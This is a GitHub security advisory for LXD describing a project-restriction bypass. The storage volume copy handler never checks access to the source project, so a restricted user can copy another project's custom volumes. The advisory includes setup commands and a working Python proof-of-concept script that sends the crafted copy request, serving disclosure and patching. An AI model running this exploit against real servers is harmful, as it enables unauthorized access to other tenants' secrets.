---
id: "ghsa-7mr3-28h5-m5vx"
title: "GHSA-7mr3-28h5-m5vx: LXD has project restriction bypass for custom volume copy across projects"
aliases:
  - "GHSA-7mr3-28h5-m5vx"
order: 79738893
ghsa:
  id: "GHSA-7mr3-28h5-m5vx"
  severity: "HIGH"
  published: "2026-11-06T19:51:16Z"
  modified: "2026-11-06T19:51:16Z"
  ecosystems:
    - "Go"
  packages:
    - "github.com/canonical/lxd"
  cwes:
    - "CWE-284"
---

# GHSA-7mr3-28h5-m5vx: LXD has project restriction bypass for custom volume copy across projects

| Field | Value |
| --- | --- |
| Advisory | GHSA-7mr3-28h5-m5vx |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N` |
| Weaknesses | [CWE-284](https://cwe.mitre.org/data/definitions/284.html) |
| Published | 2026-11-06T19:51:16Z |
| Modified | 2026-11-06T19:51:16Z |
| Reviewed by GitHub | 2026-11-06T19:51:16Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| Go | github.com/canonical/lxd | introduced 0, fixed 0.0.0-20260630083100-c5184be310b1 |  |

## Details

Reported from https://github.com/lxc/incus/security/advisories/GHSA-64f3-v33m-w89f

##### Summary

Missing authorization checks exist for custom volume copying where an attacker knowing the name of a project that they don't have access to and the name of a custom volume in that project can copy the custom volume to a new project. This issue could allow an attacker to access secrets in custom volumes they are not authorized to access.

##### Details

The storage volume creation handler authorizes creation in the target project, then passes `req.Source.Project` into the custom-volume copy path without checking that the caller can view the source volume. `req.Source.Project` is the attacker-controlled field. It is resolved to a storage volume project name and passed directly to `CreateCustomVolumeFromCopy`. No `allowPermission` or entitlement check (e.g. `CanView` on the source volume) is performed.

From my understanding, the copy must occur on the same server. However, once the copy has been done, nothing prevents a malicious actor from moving the volume to another server.

##### PoC
###### Setup

We assume the target server is remotely accessible and a user/certificate has been added.

```
# create a new project and instance
incus project create secrets
incus profile show default | incus --project secrets edit default
incus --project secrets storage volume create default secret-vol

# restrict an existing certificate to prevent access to the project
incus config trust edit cert-fp
#> set, for example
restricted: true
projects:
  - default

# verification, with the restricted certificate
incus --project secrets storage volume ls remote:default
```

###### Exploitation

The below script was partly generated. To copy the secret instance to the default project, the following command can be used.

```
python3 poc.py --url https://IP-REMOTE:8443 \
    --cert path/to/client.crt --key path/to/client.key \
    --target-project default --source-project secrets \
    --source-volume secret-vol --name copy-secret-vol \
    --pool default --source-pool default \
    --insecure
```

Wait a bit for the custom volume to be copied, then `incus storage volume ls remote:default` to see the copied instance.

```
#!/usr/bin/env python3
"""Copy a custom storage volume from another project into an allowed project."""

from __future__ import annotations

import argparse
import json
import ssl
import sys
import urllib.error
import urllib.parse
import urllib.request


def post(url: str, path: str, body: dict, cert: str, key: str, insecure: bool) -> bytes:
    ctx = ssl.create_default_context()
    if insecure:
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
    ctx.load_cert_chain(cert, key)
    req = urllib.request.Request(
        url.rstrip("/") + path,
        data=json.dumps(body).encode(),
        method="POST",
        headers={"Content-Type": "application/json", "Accept": "application/json"},
    )
    try:
        with urllib.request.urlopen(req, context=ctx) as resp:
            return resp.read()
    except urllib.error.HTTPError as exc:
        sys.stderr.write(exc.read().decode(errors="replace") + "\n")
        raise


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", required=True)
    ap.add_argument("--cert", required=True)
    ap.add_argument("--key", required=True)
    ap.add_argument("--pool", required=True)
    ap.add_argument("--target-project", required=True)
    ap.add_argument("--source-project", required=True)
    ap.add_argument("--source-volume", required=True)
    ap.add_argument("--source-pool")
    ap.add_argument("--name", required=True, help="new volume name in target project")
    ap.add_argument("--content-type", default="filesystem", choices=["filesystem", "block"])
    ap.add_argument("--volume-only", action="store_true")
    ap.add_argument("--insecure", action="store_true")
    ap.add_argument("--dry-run", action="store_true")
    args = ap.parse_args()

    source = {
        "type": "copy",
        "name": args.source_volume,
        "project": args.source_project,
        "volume_only": args.volume_only,
    }
    if args.source_pool:
        source["pool"] = args.source_pool

    body = {
        "name": args.name,
        "type": "custom",
        "content_type": args.content_type,
        "source": source,
    }
    path = "/1.0/storage-pools/{}/volumes/custom?{}".format(
        urllib.parse.quote(args.pool, safe=""),
        urllib.parse.urlencode({"project": args.target_project}),
    )
    print(json.dumps(body, indent=2))
    if args.dry_run:
        return 0
    print(post(args.url, path, body, args.cert, args.key, args.insecure).decode(errors="replace"))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
```

##### Impact

An attacker can copy instances they don't normally have access to, possibly leading to information disclosure.

## References

- WEB: <https://github.com/canonical/lxd/security/advisories/GHSA-7mr3-28h5-m5vx>
- WEB: <https://github.com/lxc/incus/security/advisories/GHSA-64f3-v33m-w89f>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-55621>
- WEB: <https://github.com/canonical/lxd/commit/8a4ed50ae855639d76021ba4bf26a50d7f2288fd>
- WEB: <https://github.com/canonical/lxd/commit/e2635a26957737ec4a77dc28dd7b84bd380881d6>
- WEB: <https://github.com/canonical/lxd/commit/eec1cf9504c18ad7c3c36ae0b62d21c05c25702c>
- PACKAGE: <https://github.com/canonical/lxd>
- WEB: <https://github.com/canonical/lxd/releases/tag/lxd-5.0.7>
- WEB: <https://github.com/canonical/lxd/releases/tag/lxd-5.21.5>
- WEB: <https://github.com/canonical/lxd/releases/tag/lxd-6.8>

## Additional data

- **aliases**: (none)
